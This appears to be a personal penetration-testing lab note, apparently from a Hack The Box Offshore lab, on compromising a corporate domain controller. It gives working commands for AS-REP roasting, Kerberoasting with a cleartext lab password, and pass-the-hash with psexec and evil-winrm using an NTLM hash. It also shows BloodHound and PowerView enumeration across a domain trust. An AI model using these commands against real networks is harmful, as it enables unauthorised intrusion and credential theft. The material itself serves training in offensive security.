# 9. 172.16.1.5 (CORP DC)

> Imported from `/tmp/opencode/htb_archives/pro/Offshore/Offshore/1. CORP/9. 172.16.1.5 (CORP-DC).pdf`
> Category: `misc`

## Page 1

172.16.1.5 (CORP-DC)

172.16.1.5 (CORP-DC)

Check for ASREP Roasting

 proxychains /usr/local/bin/GetNPUsers.py corp.local/ -no-pass -dc-ip
 172.16.1.5 -usersfile domains_users.txt


Not getting any sucessfull results




Check for Kerberoastable users

 proxychains /usr/local/bin/GetUserSPNs.py
 corp.local/ned.flanders_adm:'Lefthandedyeah!' -dc-ip 172.16.1.5 -request


We received four service accounts password hashes

## Page 2

PSexec as 'iamtheadministrator'

psexec.py

 proxychains psexec.py CORP.local/iamtheadministrator@172.16.1.5 -hashes
 'aad3b435b51404eeaad3b435b51404ee:70016778cb0524c799ac25b439bd67e0'


winrm

 proxychains evil-winrm -i 172.16.0.5 -u iamtheadministrator -H
 '70016778cb0524c799ac25b439bd67e0'


Enumerate Other Domain Trust

Found specific user that have access to the next domain

Since we are already on the DC, lets enumerate users on the next domain DEV.ADMIN.offshore.com

 # Import module
 . .\SharpHound.ps1


 # Enumerate dev.admin.offshore.local
 Invoke-Bloodhound -CollectionMethod All -Domain DEV.ADMIN.offshore.com -
 ZipFileName loot.zip




I can see that another account that normal acount allocated as domain admins is Ned_Adm

## Page 3

SVC-DEVOps is admin to WS03

## Page 4

We have successfully know the next domain controller imformation

 Get-NetDomainController -Domain dev.ADMIN.offshore.com




PowerView enumeration

Lets get domain trust in the current domain

 Get-NetDomainTrust

## Page 5

Get the current user permissions on what computer does he has. We have numbers of computer that
he can access to

 > get-netcomputer


 DC01.corp.local
 SQL01.corp.local
 FS01.corp.local
 MS01.corp.local
 WSADM.corp.local
 WEB-WIN01.corp.local
